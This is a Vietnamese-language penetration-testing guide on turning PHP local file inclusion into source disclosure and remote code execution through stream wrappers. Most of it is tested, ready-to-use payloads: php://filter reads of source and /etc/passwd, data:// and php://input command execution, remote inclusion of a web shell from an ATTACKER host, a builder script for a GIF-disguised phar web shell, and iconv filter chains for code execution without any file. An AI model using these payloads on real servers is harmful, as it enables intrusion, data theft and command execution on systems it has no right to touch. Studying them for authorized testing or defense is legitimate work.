# Wrapper của PHP

PHP không chỉ mở tệp thường. Các hàm `include`, `file_get_contents`, `fopen`... đều hiểu "wrapper", tức là đường dẫn có dạng `tên://...`. Với LFI, wrapper là vũ khí mạnh nhất: đọc mã nguồn mà không bị chạy, chạy mã của bạn mà không cần tệp nào có sẵn trên server, hoặc mở tệp nằm bên trong một tệp nén.

> **Môi trường đã chạy thử:** PHP 8.3.37 trong image `php:8.3-apache`. Image này **không có `php.ini`** nên mọi thiết lập ở giá trị mặc định: `allow_url_include=0`, `allow_url_fopen=1`, `short_open_tag=1`, `register_argc_argv=1`. Các dòng cần `allow_url_include=On` được thử bằng `php -d allow_url_include=On -S`.

## Mục lục

- [Điều kiện quan trọng nhất](#điều-kiện-quan-trọng-nhất)
- [Bảng tổng hợp](#bảng-tổng-hợp)
- [Đọc mã nguồn bằng php://filter](#đọc-mã-nguồn-bằng-phpfilter)
- [Chạy mã khi allow_url_include bật](#chạy-mã-khi-allow_url_include-bật)
- [Tệp nén với phar:// và zip://](#tệp-nén-với-phar-và-zip)
- [Chuỗi filter: chạy mã không cần tệp nào](#chuỗi-filter-chạy-mã-không-cần-tệp-nào)
- [Đọc thông báo lỗi](#đọc-thông-báo-lỗi)
- [Tham khảo](#tham-khảo)

## Điều kiện quan trọng nhất

Wrapper chỉ hoạt động khi chuỗi bạn gửi nằm **ở đầu** đường dẫn. Nếu ứng dụng ghép thêm tiền tố:

```php
include("pages/" . $_GET['page']);
```

thì `page=php://filter/...` thành `pages/php://filter/...`. PHP hiểu đó là một tệp thường và báo `Failed opening` (đã thử). Lúc này chỉ còn cách đi ngược bằng `../` và include một tệp có thật, xem [Từ LFI lên RCE](LFI-Len-RCE.md).

Ngược lại, **hậu tố** do ứng dụng tự thêm (thường là `.php`) không cản được wrapper. Bạn chỉ cần bỏ đuôi `.php` khỏi payload, các mục bên dưới đều có cách làm cụ thể.

## Bảng tổng hợp

| Wrapper | Dùng để | Điều kiện | Kết quả thử |
|---|---|---|---|
| `php://filter/convert.base64-encode/resource=index.php` | Đọc mã nguồn | Không cần gì | Chạy |
| `php://filter/resource=/etc/passwd` | Đọc tệp, không qua bộ lọc nào | Không cần gì | Chạy |
| Chuỗi filter `php://filter/convert.iconv...` | Chạy mã của bạn | Không cần gì | Chạy |
| `phar://uploads/avatar.jpg/shell.php` | Chạy tệp PHP nằm trong tệp nén zip hoặc tar | Tải được tệp lên | Chạy |
| `data://text/plain;base64,...` | Chạy mã PHP gửi kèm | `allow_url_include=On` | Chạy khi On, bị chặn khi Off |
| `php://input` | Chạy mã PHP nằm trong thân request POST | `allow_url_include=On` | Chạy khi On, bị chặn khi Off |
| `http://ATTACKER/shell.txt` | Include tệp từ máy bạn (RFI) | `allow_url_include=On` | Chạy khi On, bị chặn khi Off |
| `zip://uploads/avatar.jpg%23shell.php` | Như `phar://` | Có extension `zip` | Image Docker chính thức không có sẵn extension này |
| `expect://id` | Chạy lệnh | Có extension `expect`, rất hiếm | Chưa thử |

`allow_url_include` mặc định là Off từ rất lâu rồi, nên hãy ưu tiên chuỗi filter và `phar://`. Hai cách này không cần thay đổi thiết lập nào.

## Đọc mã nguồn bằng php://filter

Include tệp `index.php` thì mã bị chạy, bạn chỉ thấy giao diện. Bộ lọc `convert.base64-encode` biến mã nguồn thành chuỗi base64 trước khi `include` đọc nó. Chuỗi base64 không có thẻ `<?php` nên được in ra nguyên văn:

```text
?page=php://filter/convert.base64-encode/resource=index.php
```

Giải mã bằng `base64 -d` hoặc CyberChef là có mã nguồn. Mã nguồn thường lộ thêm các tệp khác (`config.php`, `db.php`), cứ thế đọc lần lượt.

**Các biến thể:**

| Payload | Khi nào dùng | Kết quả thử |
|---|---|---|
| `php://filter/convert.base64-encode/resource=index` | Ứng dụng tự thêm `.php` vào cuối | Chạy, đọc được `index.php` |
| `PhP://FilTer/convert.base64-encode/resource=index.php` | Bộ lọc chặn chữ `php://` nhưng phân biệt hoa thường | Chạy |
| `php://filter/zlib.deflate/convert.base64-encode/resource=index.php` | Trang cắt bớt đầu ra, cần nén cho ngắn | Chạy. Giải nén bằng `php -r 'echo gzinflate(base64_decode($argv[1]));' 'CHUỖI'` |
| `php://filter/convert.iconv.utf-8.utf-16le/resource=index.php` | Bộ lọc chặn chữ `base64` | Chạy. Mỗi ký tự kèm một byte null nên PHP không nhận ra thẻ mở, xem bằng Burp |
| `php://filter/read=string.rot13/resource=index.php` | Như trên | **Chỉ chạy khi `short_open_tag=Off`**. Khi On (mặc định nếu không có `php.ini`), `<?cuc` bị hiểu là thẻ mở ngắn và gây lỗi cú pháp |
| `php://filter/convert.base64-encode/resource=/flag.txt` | Trang từ chối in nội dung có chữ `FLAG` | Chạy, chuỗi base64 không còn chữ `FLAG` |

Lưu ý: `resource=` nhận đường dẫn tương đối theo thư mục của tệp đang chạy, nên `resource=index.php`, `resource=../config.php` hay `resource=/proc/self/cwd/index.php` đều được.

## Chạy mã khi allow_url_include bật

Muốn biết thiết lập này đang Off hay On, cứ gửi thử một payload `data://`. Khi Off, PHP báo thẳng `data:// wrapper is disabled in the server configuration by allow_url_include=0` (nếu bật hiển thị lỗi). Thấy dòng đó thì bỏ qua cả mục này.

**data://** (cả hai dòng đều đã thử):

```text
?page=data://text/plain;base64,PD9waHAgc3lzdGVtKCdpZCcpOyA/Pg==
?page=data:text/plain,<?php%20system('id');%20?>
```

Chuỗi base64 ở dòng đầu là `<?php system('id'); ?>`. Dòng thứ hai không cần base64 nhưng phải mã hoá dấu cách.

**php://input**: mã PHP nằm trong thân request.

```bash
curl -s -X POST --data-binary "<?php system('id'); ?>" 'http://TARGET/index.php?page=php://input'
```

**RFI**: dựng một máy chủ tĩnh trên máy bạn, đặt tệp `shell.txt` chứa `<?php system($_GET['c']); ?>`. Dùng đuôi `.txt` để máy của bạn trả về nguyên văn thay vì tự chạy mã đó.

```bash
python3 -m http.server 8000
```

```text
?page=http://ATTACKER:8000/shell.txt&c=id
```

Ứng dụng tự thêm `.php` vào cuối? Thêm `?` hoặc `%23` vào cuối URL (cả hai đều đã thử). Với `?`, phần `.php` trở thành query string. Với `%23` (dấu `#`), phần đó trở thành fragment và không được gửi đi:

```text
?page=http://ATTACKER:8000/shell.txt?
?page=http://ATTACKER:8000/shell.txt%23
```

## Tệp nén với phar:// và zip://

`phar://` mở được tệp **bên trong** một tệp nén zip hoặc tar, bất kể đuôi của tệp nén là gì. Extension Phar có sẵn trong PHP, không cần cài thêm. Đây là cách lên RCE rất gọn khi có chức năng tải lên chỉ nhận ảnh:

```bash
echo '<?php system($_GET["c"]); ?>' > shell.php
zip shell.zip shell.php
mv shell.zip avatar.jpg
```

Tải `avatar.jpg` lên, rồi gọi:

```text
?page=phar://uploads/avatar.jpg/shell.php&c=id
?page=phar:///var/www/html/uploads/avatar.jpg/shell.php&c=id
?page=phar://uploads/avatar.jpg/shell&c=id          # khi ứng dụng tự thêm .php
```

Cả ba dòng đều đã thử, tệp tar (`tar cf`) cũng chạy giống zip.

**Khi chức năng tải lên kiểm tra nội dung ảnh:** chèn `GIF89a` vào đầu tệp zip thì qua được `getimagesize()`, nhưng `phar://` từ chối mở với lỗi `internal corruption of phar (__HALT_COMPILER(); not found)`, kể cả sau khi chạy `zip -A` để sửa lại offset (đã thử). Đầu tệp không còn là chữ ký của zip, nên PHP coi nó là định dạng phar gốc và đi tìm đoạn `__HALT_COMPILER();`. Vậy hãy tạo một tệp phar thật bằng lớp `Phar` của PHP, với phần mở đầu (stub) là chữ ký GIF:

```php
<?php
// Chạy: php -d phar.readonly=0 tao_phar_shell.php
$p = new Phar("shell.phar");                                      // lúc tạo, tên tệp phải có đuôi .phar
$p->startBuffering();
$p->setStub("GIF89a<?php __HALT_COMPILER(); ?>");                  // đầu tệp là chữ ký ảnh GIF
$p->addFromString("shell.php", '<?php system($_GET["c"]); ?>');   // tệp PHP nằm bên trong
$p->stopBuffering();
rename("shell.phar", "avatar.gif");
```

Tệp `avatar.gif` được `getimagesize()` nhận là `image/gif`, lệnh `file` cũng nhận là ảnh GIF. Tải lên rồi gọi `?page=phar://uploads/avatar.gif/shell&c=id`: chạy được cả khi ứng dụng tự thêm `.php` vào cuối (đã thử trên PHP 8.3). Nếu ứng dụng không thêm đuôi thì có cách đơn giản hơn: một ảnh GIF có mã PHP ở bên trong, rồi include thẳng tệp đó, xem [Từ LFI lên RCE](LFI-Len-RCE.md#tải-tệp-lên-rồi-include).

**zip://** có cú pháp `zip://uploads/avatar.jpg%23shell.php`. Nó cần extension `zip`, mà image Docker chính thức của PHP không có sẵn. Khi thiếu, PHP báo `Unable to find the wrapper "zip"` (đã thử). Vì vậy hãy thử `phar://` trước.

`phar://` còn một công dụng khác: trên PHP 7, chỉ cần một hàm như `file_exists()` hay `getimagesize()` chạm vào đường dẫn `phar://` là metadata trong tệp phar bị unserialize (đã thử với PHP 7.4, PHP 8 không còn tự làm vậy). Xem [Insecure Deserialization với PHP](../Insecure-Deserialization/PHP.md#phar-unserialize-không-cần-gọi-unserialize).

## Chuỗi filter: chạy mã không cần tệp nào

Đây là kỹ thuật mạnh nhất cho LFI trên PHP hiện đại: **chỉ cần điều khiển được phần đầu đường dẫn** của `include`, không cần `allow_url_include`, không cần tải tệp nào lên.

**Ý tưởng:** mỗi bộ lọc `convert.iconv.X.Y` chuyển bảng mã và để lại vài byte rác ở đầu dữ liệu. Ghép hàng trăm bộ lọc theo đúng thứ tự, xen kẽ với `convert.base64-decode` để dọn rác, người ta "viết" được bất kỳ chuỗi nào vào đầu nội dung. Khi `include` đọc kết quả, nó thấy `<?=...?>` ở đầu và chạy luôn. Nội dung gốc của tệp trong `resource=` không quan trọng.

Không ai viết tay chuỗi này. Dùng công cụ `php_filter_chain_generator`: nó chỉ sinh chuỗi trên máy bạn, không gửi request nào.

```bash
git clone https://github.com/synacktiv/php_filter_chain_generator
cd php_filter_chain_generator
python3 php_filter_chain_generator.py --chain '<?=`$_GET[0]`;;?>'
```

Dòng kết quả bắt đầu bằng `php://filter/convert.iconv...` và kết thúc bằng `resource=php://temp`. Gửi nó vào tham số bị lỗi, kèm lệnh ở tham số `0`:

```text
?page=php://filter/convert.iconv.UTF8.CSISO2022KR|convert.base64-encode|...|resource=php://temp&0=id
```

Kết quả thử:

- Chuỗi dài khoảng 3500 ký tự, gửi qua GET vẫn lọt giới hạn mặc định của Apache. Tham số nhận cả POST thì gửi qua POST cho chắc.
- Đổi `resource=php://temp` thành một tệp có thật như `resource=/etc/passwd` vẫn chạy.
- **Ứng dụng tự thêm `.php`:** đổi đuôi thành `resource=index`, PHP sẽ ghép ra `index.php`, là tệp chắc chắn có thật (đã thử).
- Payload ``<?=`$_GET[0]`;;?>`` được chọn vì ngắn: dấu backtick chạy lệnh shell, `<?=` in kết quả ra. Chuỗi càng ngắn thì chuỗi filter càng ngắn. Hai dấu `;;` là để độ dài khớp với base64, cứ giữ nguyên.
- Image dựa trên Debian, Ubuntu (dùng iconv của glibc) chạy tốt. Image Alpine dùng musl, thiếu nhiều bảng mã nên chuỗi có thể không chạy (chưa thử).

## Đọc thông báo lỗi

Khi ứng dụng bật hiển thị lỗi, thông báo của PHP cho biết rất nhiều:

| Thông báo | Ý nghĩa |
|---|---|
| `Failed opening 'pages/php://filter/...' for inclusion` | Có tiền tố, wrapper không dùng được |
| `include(/etc/passwd.php): Failed to open stream` | Ứng dụng tự thêm `.php` |
| `data:// wrapper is disabled in the server configuration by allow_url_include=0` | `allow_url_include` đang Off |
| `Unable to find the wrapper "zip"` | Thiếu extension `zip`, dùng `phar://` |
| `internal corruption of phar` | Tệp nén bị hỏng hoặc có dữ liệu chèn ở đầu |
| `Parse error: syntax error` khi include | Mã PHP bị lỗi cú pháp, hoặc gặp chuỗi như `<?cuc` khi `short_open_tag` đang bật |

## Tham khảo

- [PayloadsAllTheThings: File Inclusion, Wrappers](https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/File%20Inclusion/Wrappers.md)
- [Tài liệu PHP: Supported Protocols and Wrappers](https://www.php.net/manual/en/wrappers.php)
- [Synacktiv: php_filter_chain_generator](https://github.com/synacktiv/php_filter_chain_generator)
- [HackTricks: LFI2RCE via PHP Filters](https://hacktricks.wiki/en/pentesting-web/file-inclusion/lfi2rce-via-php-filters.html)
